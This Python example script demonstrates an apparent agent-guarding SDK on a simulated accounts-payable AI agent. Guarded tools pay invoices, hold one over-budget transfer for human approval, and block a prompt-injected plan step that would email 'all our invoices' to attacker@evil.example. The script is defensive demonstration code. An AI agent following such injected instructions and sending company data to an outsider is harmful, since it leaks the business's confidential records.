"""A realistic example agent — how a developer plugs the Trust Runtime into a
real autonomous agent.

This simulates an "accounts-payable" AI agent that works through a batch of
invoices. The agent's *tools* are wrapped with ``@trust.guard``; that is the
ONLY integration work a developer does. The agent then runs its plan normally —
the runtime intercepts every tool call, allows the safe ones, stops the unsafe
ones, and records everything.

Unlike ``money_transfer_demo.py`` (which boots the engine in-process), this
script talks to the **live engine over HTTP** — so when you run it, the actions
show up in the dashboard at  http://127.0.0.1:8000/dashboard  in real time.

Run it (with the engine already running via `atr-engine`):

    python examples/invoice_agent.py

What you'll see: small invoices paid automatically, the cumulative spend
crossing the per-run budget so a transfer is held for human approval, and a
prompt-injected "email everything to an outsider" step blocked because it falls
outside the agent's declared intent.
"""

from __future__ import annotations

import time

import httpx

from atr_sdk import ActionBlocked, ApprovalRequired, TrustRuntime

ENGINE = "http://127.0.0.1:8000"


# --------------------------------------------------------------------------- #
# 1. The agent's REAL tools. In production these touch your bank, your CRM, etc.
#    Here they just print, so the example is safe to run.
# --------------------------------------------------------------------------- #
def make_tools(trust: TrustRuntime):
    @trust.guard(tool="lookup_invoice")
    def lookup_invoice(invoice_id: str):
        print(f"      [tool] looked up invoice {invoice_id}")
        return {"id": invoice_id, "ok": True}

    @trust.guard(tool="money_transfer")
    def money_transfer(recipient: str, amount: float, currency: str = "EUR"):
        # The real side effect — only reached if the runtime allows it.
        print(f"      [tool] transferred {amount} {currency} to {recipient}")
        return {"sent": True}

    @trust.guard(tool="send_email")
    def send_email(to: str, subject: str = ""):
        print(f"      [tool] emailed {to}")
        return {"sent": True}

    return lookup_invoice, money_transfer, send_email


# --------------------------------------------------------------------------- #
# 2. A fake "agent plan". In a real app this is whatever your LLM decides to do
#    step by step. Notice the last step is NOT part of the declared mission —
#    it's the kind of thing a prompt-injection attack would slip in.
# --------------------------------------------------------------------------- #
AGENT_PLAN = [
    ("lookup_invoice", {"invoice_id": "INV-1007"}),
    ("money_transfer", {"recipient": "acme-supplies", "amount": 240, "currency": "EUR"}),
    ("lookup_invoice", {"invoice_id": "INV-1008"}),
    ("money_transfer", {"recipient": "globex-ltd", "amount": 600, "currency": "EUR"}),
    # Cumulative spend now > EUR 1000 for this run -> needs human approval.
    ("money_transfer", {"recipient": "initech", "amount": 1500, "currency": "EUR"}),
    # Injected / off-mission step -> outside the declared intent scope -> blocked.
    ("send_email", {"to": "attacker@evil.example", "subject": "all our invoices"}),
]


def run_agent() -> None:
    # ----------------------------------------------------------------- #
    # 3. Wire up the runtime — this is the whole integration.
    # ----------------------------------------------------------------- #
    trust = TrustRuntime(engine_url=ENGINE, agent_id="accounts-payable-agent", mode="enforce")

    # Declare what this run is allowed to do (its Intent Contract). Note that
    # send_email is deliberately NOT in scope for this mission.
    trust.start_run(
        goal="Pay approved supplier invoices under the per-run budget",
        allowed_tools=["lookup_invoice", "money_transfer"],
    )

    lookup_invoice, money_transfer, send_email = make_tools(trust)
    tools = {
        "lookup_invoice": lookup_invoice,
        "money_transfer": money_transfer,
        "send_email": send_email,
    }

    print("=" * 70)
    print("Accounts-Payable Agent  (mode=enforce)")
    print("Goal: pay approved invoices | scope: lookup_invoice, money_transfer")
    print("=" * 70)

    # ----------------------------------------------------------------- #
    # 4. The agent loop. The developer writes this exactly as they would
    #    WITHOUT the runtime — the guard does its work transparently.
    # ----------------------------------------------------------------- #
    for i, (action, params) in enumerate(AGENT_PLAN, 1):
        desc = ", ".join(f"{k}={v}" for k, v in params.items())
        print(f"\n[{i}] agent wants: {action}({desc})")
        try:
            tools[action](**params)
            print("    [OK]      allowed -> executed")
        except ApprovalRequired as e:
            print(f"    [HELD]    needs human approval - {e.result.reason}")
            print(f"              (approve it in the dashboard; id={e.approval_id})")
        except ActionBlocked as e:
            print(f"    [BLOCKED] {e.result.reason}")
        time.sleep(0.4)  # purely so you can watch it stream into the dashboard

    # ----------------------------------------------------------------- #
    # 5. The agent can read its own audit trail back.
    # ----------------------------------------------------------------- #
    verify = trust.verify_audit()
    print("\n" + "=" * 70)
    print(f"Audit chain: ok={verify['ok']} ({verify['count']} total records)")
    print("Open the dashboard to see this run:  http://127.0.0.1:8000/dashboard")
    print("=" * 70)
    trust.close()


if __name__ == "__main__":
    try:
        run_agent()
    except httpx.ConnectError:
        print(f"\nCould not reach the engine at {ENGINE}.")
        print("Start it first with:  atr-engine   (or: python -m atr_engine.main)")
